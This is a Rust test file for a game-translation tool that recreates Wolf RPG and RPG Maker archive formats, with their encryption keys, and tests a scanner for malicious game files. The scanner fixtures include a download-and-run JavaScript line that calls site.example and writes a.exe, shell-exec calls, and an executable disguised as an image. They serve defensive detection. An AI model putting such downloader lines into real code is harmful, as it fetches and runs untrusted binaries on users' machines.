    // Защищённый автором файл: честный отказ
    let d = temp("wolf_pro");
    put(&d, "Game.exe", "MZ");
    put(&d, "Data/BasicData/Game.dat", b"\x07P123456789012345678901234567890");
    let e = extract(&detect(&d).unwrap(), None).unwrap_err();
    assert!(e.contains("защищён автором"), "{e}");
}

/// Архив DXArchive без сжатия: версии 5 и 6 отличаются шириной чисел.
fn dxa_old(list: &[(&str, Vec<u8>)], version: u16, word: &[u8]) -> Vec<u8> {
    let w = if version == 5 { 4 } else { 8 };
    let key = dxa::old_key(word);
    let head = if version == 5 { 28 } else { 48 };
    let (body, table, files, dirs) = dxa_tables(list, w, false, &|_, d, _| {
        let mut b = d.to_vec();
        let n = d.len();
        b.iter_mut().enumerate().for_each(|(i, x)| *x ^= key[(n + i) % 12]);
        (b, u64::MAX, u64::MAX)
    });
    let mut o = b"DX".to_vec();
    o.extend(version.to_le_bytes());
    o.extend(u(table.len()));
    for n in [head, head + body.len(), files, dirs] {
        o.extend(&(n as u64).to_le_bytes()[..w]);
    }
    o.resize(head, 0);
    let xor = |v: &mut Vec<u8>| v.iter_mut().enumerate().for_each(|(i, x)| *x ^= key[i % 12]);
    xor(&mut o);
    o.extend(body);
    let mut t = table;
    xor(&mut t);
    o.extend(t);
    o
}

type Pack<'a> = &'a dyn Fn(&str, &[u8], &str) -> (Vec<u8>, u64, u64);

/// Тела файлов и таблицы. Папка в пути одна или её нет.
fn dxa_tables(list: &[(&str, Vec<u8>)], w: usize, huff: bool, pack: Pack) -> (Vec<u8>, Vec<u8>, usize, usize) {
    let (mut body, mut names) = (vec![], vec![]);
    let mut name = |s: &str| -> usize {
        let at = names.len();
        let mut up = s.to_uppercase().into_bytes();
        up.resize((s.len() / 4 + 1) * 4, 0);
        names.extend(((up.len() / 4) as u16).to_le_bytes());
        names.extend([0, 0]);
        names.extend(&up);
        let mut low = s.as_bytes().to_vec();
        low.resize(up.len(), 0);
        names.extend(low);
        at
    };
    let mut folders: Vec<&str> = list.iter().filter_map(|f| f.0.split_once('/')).map(|x| x.0).collect();
    folders.dedup();
    let row = |name: usize, attr: u64, at: u64, size: u64, lz: u64, hf: u64| -> Vec<u8> {
        let mut o = vec![];
        [name as u64, attr].iter().for_each(|n| o.extend(&n.to_le_bytes()[..w]));
        o.extend([0; 24]);
        let mut v = vec![at, size, lz];
        if huff {
            v.push(hf);
        }
        v.iter().for_each(|n| o.extend(&n.to_le_bytes()[..w]));
        o
    };
    let dir_size = 4 * w;
    let one = row(0, 0, 0, 0, 0, 0).len();
    let (mut rows, mut dirs) = (vec![], vec![]);
    let root = name("");
    rows.extend(row(root, 0x10, 0, 0, u64::MAX, u64::MAX));
    let dir = |own: usize, up: u64, n: usize, at: usize| -> Vec<u8> { [own as u64, up, n as u64, at as u64].iter().flat_map(|n| n.to_le_bytes()[..w].to_vec()).collect() };
    dirs.extend(dir(0, u64::MAX, folders.len(), one));
    for (i, f) in folders.iter().enumerate() {
        rows.extend(row(name(f), 0x10, ((i + 1) * dir_size) as u64, 0, u64::MAX, u64::MAX));
    }
    for (i, f) in folders.iter().enumerate() {
        let inside: Vec<_> = list.iter().filter(|x| x.0.starts_with(&format!("{f}/"))).collect();
        dirs.extend(dir((i + 1) * one, 0, inside.len(), rows.len()));
        for (n, d) in inside {
            let (b, lz, hf) = pack(&n[f.len() + 1..], d, f);
            rows.extend(row(name(&n[f.len() + 1..]), 0x20, body.len() as u64, d.len() as u64, lz, hf));
            body.extend(b);
        }
    }
    let (a, b) = (names.len(), names.len() + rows.len());
    (body, [names, rows, dirs].concat(), a, b)
}

/// Сжатие, как у DXArchive: сначала повторы, потом код Хаффмана.
fn press(d: &[u8]) -> (Vec<u8>, usize) {
    let mut lz = vec![];
    let mut i = 0;
    while i < d.len() {
        if i > 0 && d[i..].iter().take_while(|b| **b == d[i - 1]).count() >= 8 {
            // Ключ 1: код выше ключа сдвинут на единицу
            lz.extend([1, (4 << 3) + 1, 0]);
            i += 8;
        } else {
            lz.push(d[i]);
            if d[i] == 1 {
                lz.push(1);
            }
            i += 1;
        }
    }
    let mut out = [u(d.len()), u(lz.len() + 9)].concat();
    out.push(1);
    out.extend(lz);
    let n = out.len();
    (huffman(&out), n)
}

fn huffman(d: &[u8]) -> Vec<u8> {
    let mut w = [0u64; 511];
    d.iter().for_each(|b| w[*b as usize] += 1);
    let mut bits = String::new();
    for n in [d.len(), 0] {
        bits += &format!("{:06b}{n:032b}", 31);
    }
    for i in 0..256 {
        let was = if i == 0 { 0 } else { w[i - 1] };
        let (m, v) = if w[i] < was { (1, was - w[i]) } else { (0, w[i] - was) };
        bits += &format!("{:03b}{m}{v:016b}", 7);
    }
    let mut out: Vec<u8> = bits.as_bytes().chunks(8).map(|c| c.iter().enumerate().fold(0, |a, (i, b)| a | (b - b'0') << (7 - i))).collect();
    let (mut up, mut free) = ([(0usize, 0u8); 511], (0..256usize).collect::<Vec<_>>());
    for node in 256..511 {
        for bit in 0..2 {
            let k = *free.iter().min_by_key(|k| (w[**k], **k)).unwrap();
            free.retain(|x| *x != k);
            up[k] = (node, bit);
            w[node] += w[k];
        }
        free.push(node);
    }
    let mut code = vec![];
    for b in d {
        let (mut k, mut path) = (*b as usize, vec![]);
        while k != 510 {
            path.push(up[k].1);
            k = up[k].0;
        }
        code.extend(path.into_iter().rev());
    }
    out.extend(code.chunks(8).map(|c| c.iter().enumerate().fold(0, |a, (i, b)| a | b << i)));
    out
}

fn dxa_new(list: &[(&str, Vec<u8>)], word: &[u8]) -> Vec<u8> {
    let xor = |v: &mut [u8], key: &[u8], pos: usize| v.iter_mut().enumerate().for_each(|(i, x)| *x ^= key[(pos + i) % 7]);
    let (body, table, files, dirs) = dxa_tables(list, 8, true, &|n, d, up| {
        let (mut b, lz) = press(d);
        let key = dxa::new_key(&[word, n.to_uppercase().as_bytes(), up.to_uppercase().as_bytes()].concat());
        xor(&mut b, &key, d.len());
        let h = b.len() as u64;
        (b, lz as u64, h)
    });
    let mut o = b"DX\x08\0".to_vec();
    o.extend(u(table.len()));
    for n in [64, 64 + body.len(), files, dirs] {
        o.extend((n as u64).to_le_bytes());
    }
    o.extend(u(932));
    o.extend(u(0));
    o.push(0xff);
    o.resize(64, 0);
    o.extend(body);
    let mut t = press(&table).0;
    xor(&mut t, &dxa::new_key(word), 0);
    o.extend(t);
    o
}

#[test]
fn wolf_packed() {
    let word = b"WLFRPrO!p(;s5((8P@((UFWlu$#5(=";
    let list = wolf_files();
    for (n, pack) in [("v5", dxa_old(&list, 5, b"\x0f\x53\xe1\x3e\x04\x37\x12\x17\x60\x0f\x53\xe1")), ("v6", dxa_old(&list, 6, b"8P@(rO!p;s58")), ("v8", dxa_new(&list, word))] {
        let d = temp(&format!("wolf_{n}"));
        put(&d, "Game.exe", "MZ");
        put(&d, "Data.wolf", &pack);
        let g = detect(&d).unwrap();
        assert_eq!(g.name, "静かな町", "{n}");
        check_wolf(&texts(&g));
        let a = Assets::open(&g);
        let i = a.list();
        assert_eq!(i.len(), 1);
        assert_eq!((i[0].path.as_str(), a.read(&i[0].path, i[0].pack.as_deref()).unwrap()), ("Data/Picture/a.png", b"PNG".to_vec()));
        let was = snap(&d);
        wolf::install(&g, &dict(json!({"薬草": "Трава"})), false).unwrap();
        assert!(!d.join("Data.wolf").exists() && d.join("Data/Picture/a.png").is_file());
        assert_eq!(detect(&d).unwrap().name, g.name);
        check_wolf(&texts(&g));
        // Правка перевода после установки доходит до файла
        wolf::install(&g, &dict(json!({"薬草": "Зелье"})), false).unwrap();
        let db = fs::read(d.join("Data/BasicData/DataBase.dat")).unwrap();
        let want = ws("Зелье", false);
        assert!(db.windows(want.len()).any(|w| w == want));
        wolf::uninstall(&d).unwrap();
        assert_eq!(was, snap(&d), "{n}");
        assert!(!d.join("Data").exists());
    }
}

#[test]
fn wolf_codes() {
    assert!(mask::same_codes("wolf", "@1\n\\r[町,まち]の\\c[\\cself[3]]夜", "\\c[\\cself[3]]Ночь города"));
    let m = mask::mask("wolf", "@2\n\\r[町,まち]の\n夜");
    assert_eq!(m.text, "町の夜");
    assert_eq!(mask::unmask(&m, "Ночь").unwrap(), "@2\nНочь");
}

// ── RPG Maker XP, VX, Ace ──

fn ri(n: i64) -> Vec<u8> {
    match n {
        0 => vec![0],
        1..=122 => vec![n as u8 + 5],
        _ => vec![2, n as u8, (n >> 8) as u8],
    }
}
fn rs(s: &str) -> Vec<u8> {
    [b"\"".to_vec(), ri(s.len() as i64), s.as_bytes().to_vec()].concat()
}
fn ra(v: &[Vec<u8>]) -> Vec<u8> {
    [b"[".to_vec(), ri(v.len() as i64), v.concat()].concat()
}
fn sym(s: &str) -> Vec<u8> {
    [b":".to_vec(), ri(s.len() as i64), s.as_bytes().to_vec()].concat()
}
fn ro(class: &str, v: &[(&str, Vec<u8>)]) -> Vec<u8> {
    let mut o = [b"o".to_vec(), sym(class), ri(v.len() as i64)].concat();
    v.iter().for_each(|(k, x)| o.extend([sym(&format!("@{k}")), x.clone()].concat()));
    o
}
fn rc(code: i64, args: &[Vec<u8>]) -> Vec<u8> {
    ro("RPG::EventCommand", &[("parameters", ra(args)), ("indent", b"i\0".to_vec()), ("code", [b"i".to_vec(), ri(code)].concat())])
}
fn dump(v: Vec<u8>) -> Vec<u8> {
    [vec![4, 8], v].concat()
}

fn rgss_files(e: &str) -> Vec<(String, Vec<u8>)> {
    let list = ra(&[
        rc(101, &[rs("The gate is")]),
        rc(401, &[rs("closed today.")]),
        rc(102, &[ra(&[rs("Knock"), rs("Leave")]), b"i\0".to_vec()]),
        rc(355, &[rs("show('He waits outside')")]),
        rc(231, &[rs("title_picture")]),
    ]);
    let event = ro("RPG::Event", &[("pages", ra(&[ro("RPG::Event::Page", &[("list", list)])]))]);
    let map = ro("RPG::Map", &[("events", [b"{\x06i\x06".to_vec(), event].concat()), ("display_name", rs("Old gate"))]);
    let items = ra(&[b"0".to_vec(), ro("RPG::Item", &[("name", rs("Herb")), ("description", rs("Heals a little.")), ("price", b"f\x081.5".to_vec())])]);
    let sys = ro("RPG::System", &[("game_title", rs("Gate Tale")), ("switches", ra(&[b"0".to_vec(), rs("Gate open")])), ("words", ro("RPG::System::Words", &[("gold", rs("Coins"))]))]);
    let z = |s: &str| {
        use std::io::Write;
        let mut z = flate2::write::ZlibEncoder::new(vec![], flate2::Compression::default());
        z.write_all(s.as_bytes()).unwrap();
        z.finish().unwrap()
    };
    let main = if e == "rvdata2" { "rgss_main { SceneManager.run }" } else { "begin\n  $scene = Scene_Title.new\n  while $scene != nil\n    $scene.main\n  end\nend" };
    let scripts = marshal::scripts(&[(1, b"Vocab".to_vec(), z("module Vocab\n  Save = \"Save\"\n  Won = \"%s was victorious!\" # note \"skip me now\"\nend")), (300, b"Main".to_vec(), z(main)), (400, b"".to_vec(), z(""))], e == "rvdata2");
    vec![(format!("Data/Map001.{e}"), dump(map)), (format!("Data/Items.{e}"), dump(items)), (format!("Data/System.{e}"), dump(sys)), (format!("Data/Scripts.{e}"), scripts), ("Graphics/Titles/t.png".into(), b"PNG".to_vec())]
}

fn check_rgss(v: &[(String, bool)]) {
    for s in ["The gate is\nclosed today.", "Knock", "Leave", "He waits outside", "Old gate", "Herb", "Heals a little.", "Gate Tale", "Gate open", "Coins", "Save", "%s was victorious!"] {
        assert!(has(v, s), "{s}: {v:?}");
    }
    assert!(!v.iter().any(|x| x.0.contains("title_picture") || x.0.contains("skip me")));
}

fn step(k: &mut u32) -> u32 {
    let was = *k;
    *k = k.wrapping_mul(7).wrapping_add(3);
    was
}
fn crypt(d: &[u8], mut k: u32) -> Vec<u8> {
    d.chunks(4).flat_map(|c| { let b = step(&mut k).to_le_bytes(); c.iter().zip(b).map(|(a, b)| a ^ b).collect::<Vec<_>>() }).collect()
}

fn rgssad(list: &[(String, Vec<u8>)], v: u8) -> Vec<u8> {
    let mut o = b"RGSSAD\0".to_vec();
    o.push(v);
    if v == 1 {
        let mut k = 0xDEAD_CAFE;
        for (n, d) in list {
            o.extend((n.len() as u32 ^ step(&mut k)).to_le_bytes());
            n.replace('/', "\\").bytes().for_each(|b| o.push(b ^ step(&mut k) as u8));
            o.extend((d.len() as u32 ^ step(&mut k)).to_le_bytes());
            o.extend(crypt(d, k));
        }
        return o;
    }
    o.extend(u(1234));
    let k = 1234 * 9 + 3;
    let mut at = 12 + list.iter().map(|x| 16 + x.0.len()).sum::<usize>() + 4;
    for (n, d) in list {
        [at, d.len(), 77, n.len()].iter().for_each(|x| o.extend((*x as u32 ^ k).to_le_bytes()));
        n.replace('/', "\\").bytes().enumerate().for_each(|(i, b)| o.push(b ^ k.to_le_bytes()[i % 4]));
        at += d.len();
    }
    o.extend(k.to_le_bytes());
    list.iter().for_each(|x| o.extend(crypt(&x.1, 77)));
    o
}

/// Названия разделов скриптов, какими их увидит игра.
fn sections(d: &[u8]) -> Vec<String> {
    marshal::load(d).unwrap().list().iter().map(|s| s.list()[1].text().unwrap()).collect()
}

#[test]
fn rgss_full_cycle() {
    for (e, pack, label) in [("rxdata", "Game.rgssad", "RPG Maker XP"), ("rvdata", "Game.rgss2a", "RPG Maker VX"), ("rvdata2", "Game.rgss3a", "RPG Maker VX Ace")] {
        for packed in [false, true] {
            let d = temp(&format!("{e}_{packed}"));
            put(&d, "Game.exe", "MZ");
            put(&d, "Game.ini", format!("[Game]\r\nTitle=Gate Tale\r\nScripts=Data\\Scripts.{e}\r\n"));
            let list = rgss_files(e);
            if packed {
                put(&d, pack, rgssad(&list, if e == "rvdata2" { 3 } else { 1 }));
            } else {
                list.iter().for_each(|(n, b)| put(&d, n, b));
            }
            let g = detect(&d).unwrap();
            assert_eq!((g.engine, g.label.as_str(), g.name.as_str()), (Engine::Rgss, label, "Gate Tale"));
            check_rgss(&texts(&g));
            let a = Assets::open(&g);
            let i = a.list();
            assert_eq!((i.len(), a.read(&i[0].path, i[0].pack.as_deref()).unwrap()), (1, b"PNG".to_vec()));
            let was = snap(&d);
            let dic = dict(json!({"Day 5\tA": "День 5", "Herb": "Трава"}));
            rgss::install(&g, &dic, true, "ru").unwrap();
            let once = snap(&d);
            rgss::install(&g, &dic, false, "ru").unwrap();
            assert_eq!(once, snap(&d), "второй раз менять нечего");
            assert!(rgss::installed(&d));
            let name = format!("Data/Scripts.{e}");
            let s = if packed { rgss::packs(&d)[0].1.read(&name).unwrap() } else { fs::read(d.join(&name)).unwrap() };
            assert_eq!(sections(&s), ["Vocab", "OctopusBridge", "Main", ""]);
            check_rgss(&texts(&g));
            let t = fs::read_to_string(d.join("ob_translation/live/dict.txt")).unwrap();
            for l in ["S\tcyrillic\t1", "T\tDay 5 A\tДень 5", "T\tDay %1 A\tДень %1", "T\tHERB\tТРАВА"] {
                assert!(t.lines().any(|x| x == l), "{l}: {t}");
            }
            rgss::uninstall(&d).unwrap();
            assert_eq!(was, snap(&d), "{label} {packed}");
        }
    }
}

#[test]
fn rgss_read_only_archive() {
    let d = temp("ace_locked");
    put(&d, "Game.exe", "MZ");
    put(&d, "Game.rgss3a", rgssad(&rgss_files("rvdata2"), 3));
    let p = d.join("Game.rgss3a");
    let lock = |on: bool| {
        let mut m = p.metadata().unwrap().permissions();
        m.set_readonly(on);
        fs::set_permissions(&p, m).unwrap();
    };
    lock(true);
    let was = snap(&d);
    rgss::install(&detect(&d).unwrap(), &dict(json!({})), false, "ru").unwrap();
    assert_ne!(was[&p], fs::read(&p).unwrap());
    rgss::uninstall(&d).unwrap();
    assert_eq!(was, snap(&d));
    assert!(p.metadata().unwrap().permissions().readonly());
    lock(false);
}

#[test]
fn rgss_updated_archive_is_left_alone() {
    let d = temp("rgss_update");
    put(&d, "Game.exe", "MZ");
    put(&d, "Game.rgss3a", rgssad(&rgss_files("rvdata2"), 3));
    let g = detect(&d).unwrap();
    rgss::install(&g, &dict(json!({})), false, "ru").unwrap();
    // Автор выпустил обновление: наш журнал к новому архиву не подходит
    let mut list = rgss_files("rvdata2");
    list.insert(0, ("Data/New.rvdata2".into(), vec![1; 9000]));
    let fresh = rgssad(&list, 3);
    put(&d, "Game.rgss3a", &fresh);
    rgss::uninstall(&d).unwrap();
    assert_eq!(fs::read(d.join("Game.rgss3a")).unwrap(), fresh);
}

#[test]
fn rgss_talks_through_files() {
    use std::sync::{Arc, Mutex};
    let d = temp("rgss_live");
    let got = Arc::new(Mutex::new(vec![]));
    let g = got.clone();
    let s = ob_core::bridge::Session::new(Box::new(move |m| g.lock().unwrap().extend(m)));
    assert!(!rgss::exchange(&d, &s));
    put(&d, "ob_translation/live/ask.json", r#"{"rev":0,"missed":["New line"],"state":{"ready":true}}"#);
    s.state("vars");
    s.publish([("Old 5".to_string(), "Старый 5".to_string())]);
    s.send(json!({"op": "set", "id": "v1", "value": 7, "on": true}));
    assert!(rgss::exchange(&d, &s) && s.met());
    assert_eq!(*got.lock().unwrap(), ["New line"]);
    let t = fs::read_to_string(d.join("ob_translation/live/answer.txt")).unwrap();
    for l in ["R\t1", "W\tvars", "T\tOld %1\tСтарый %1", "C\tset\tid=sv1\tvalue=n7\ton=b1"] {
        assert!(t.lines().any(|x| x == l), "{l}: {t}");
    }
    assert!(!d.join("ob_translation/live/ask.json").exists());
}

// ── Проверка игры до запуска ──

/// Вид находки и файл.
fn marks(g: &ob_core::detect::Game) -> Vec<(&'static str, String)> {
    guard::check(g).marks.into_iter().map(|m| (m.kind, m.file)).collect()
}

/// Самая короткая «программа Windows»: заголовок и подпись PE.
fn pe() -> Vec<u8> {
    let mut v = vec![0; 68];
    v[..2].copy_from_slice(b"MZ");
    v[60] = 64;
    v[64..].copy_from_slice(b"PE\0\0");
    v
}

#[test]
fn guard_reads_web_games() {
    let d = temp("ob_guard_");
    for (n, b) in tyrano_files() {
        put(&d, n, b);
    }
    put(&d, "Rain.exe", "MZ");
    let g = detect(&d).unwrap();
    assert_eq!(marks(&g), vec![], "честная игра");
    // Переведённая игра не должна пугать нашими же файлами
    tyrano::install(&g, &dict(json!({"Go home": "Домой"})), Some("http://127.0.0.1:5000/x"), "ru").unwrap();
    assert_eq!(marks(&g), vec![], "наш перевод");
    let was = snap(&d);
    put(&d, "data/others/plug.js", "\nrequire('child_process').exec('x')");
    put(&d, "data/bgimage/sky.png", pe());
    put(&d, "Rain/readme.bat", "echo");
    put(&d, "Other.exe", "MZ");
    let r = guard::check(&g);
    let got: Vec<_> = r.marks.iter().map(|m| (m.kind, m.level, m.file.as_str(), m.line)).collect();
    assert_eq!(got, [("fake", 2, "data/bgimage/sky.png", 0), ("run", 2, "data/others/plug.js", 2), ("exe", 1, "Other.exe", 0), ("script", 1, "Rain/readme.bat", 0)]);
    assert!(r.scripts >= 4 && r.unread == 0 && was.iter().all(|(p, b)| fs::read(p).unwrap() == *b), "проверка только читает");
}

/// Скачать и сразу запустить: это уже не «бывает и у честных игр».
#[test]
fn guard_downloader_is_the_worst() {
    let d = temp("ob_guard_");
    for (n, b) in tyrano_files() {
        put(&d, n, b);
    }
    put(&d, "Rain.exe", "MZ");
    put(&d, "data/others/a.js", "fetch('https://site.example/a').then(b => fs.writeFileSync('a.exe', b));\nrequire('child_process').exec('a.exe')");
    put(&d, "data/others/b.js", "require('child_process').exec('x')");
    let r = guard::check(&detect(&d).unwrap());
    let got: Vec<_> = r.marks.iter().map(|m| (m.level, m.kind, m.file.rsplit('/').next().unwrap())).collect();
    assert_eq!(got, [(3, "run", "a.js"), (3, "load", "a.js"), (2, "run", "b.js"), (1, "net", "a.js")]);
}

/// Отметка «проверено» держится на подписи файла, поэтому подпись есть у каждой находки.
#[test]
fn guard_stamps_every_finding() {
    let d = temp("ob_guard_");
    for (n, b) in tyrano_files() {
        put(&d, n, b);
    }
    put(&d, "Rain.exe", "MZ");
    put(&d, "data/others/b.js", "require('child_process').exec('x')");
    let stamps = |body: &str| {
        put(&d, "extra.bat", body);
        let m = guard::check(&detect(&d).unwrap()).marks;
        assert!(m.len() == 2 && m.iter().all(|m| !m.stamp.is_empty()));
        m.into_iter().map(|m| m.stamp).collect::<Vec<_>>()
    };
    let (a, same, b) = (stamps("echo 1"), stamps("echo 1"), stamps("echo 2"));
    assert_eq!(a, same);
    assert!(a[0] == b[0] && a[1] != b[1], "меняется только подпись изменённого файла");
}

#[test]
fn guard_looks_into_asar() {
    let d = temp("ob_guard_");
    let mut list: Vec<(String, Vec<u8>)> = tyrano_files().into_iter().map(|(n, b)| (n.to_string(), b)).collect();
    list.push(("main.js".into(), b"navigator.mediaDevices.getUserMedia({})".to_vec()));
    list.push(("data/tool.exe".into(), b"MZ".to_vec()));
    put(&d, "resources/app.asar", asar(&list));
    put(&d, "Rain.exe", "MZ");
    assert_eq!(marks(&detect(&d).unwrap()), [("fake", "app.asar: data/tool.exe".to_string()), ("camera", "app.asar: main.js".into())]);
}

#[test]
fn guard_reads_ruby_and_wolf() {
    let d = temp("ob_guard_");
    for (n, b) in rgss_files("rvdata2") {
        put(&d, &n, b);
    }
    put(&d, "Game.exe", "MZ");
    let g = detect(&d).unwrap();
    assert_eq!(marks(&g), vec![], "честная игра");
    rgss::install(&g, &dict(json!({"a": "b"})), true, "ru").unwrap();
    assert_eq!(marks(&g), vec![], "наш загрузчик");
    rgss::uninstall(&g.root).unwrap();
    let mut z = flate2::write::ZlibEncoder::new(vec![], flate2::Compression::fast());
    std::io::Write::write_all(&mut z, b"x = 1\nIO.popen('x')").unwrap();
    put(&d, "Data/Scripts.rvdata2", marshal::scripts(&[(1, b"Window_Base".to_vec(), z.finish().unwrap())], true));
    assert_eq!(marks(&g), [("run", "Scripts: Window_Base".to_string())]);
    put(&d, "Data/Scripts.rvdata2", "broken");
    assert!(guard::check(&g).unread > 0, "непрочитанное не выдаём за чистое");

    let w = temp("ob_guard_");
    for (n, b) in wolf_files() {
        put(&w, &format!("Data/{n}"), b);
    }
    put(&w, "Game.exe", "MZ");
    let r = guard::check(&detect(&w).unwrap());
    assert!(r.marks.is_empty() && r.scripts == 0 && r.files > 1);
}
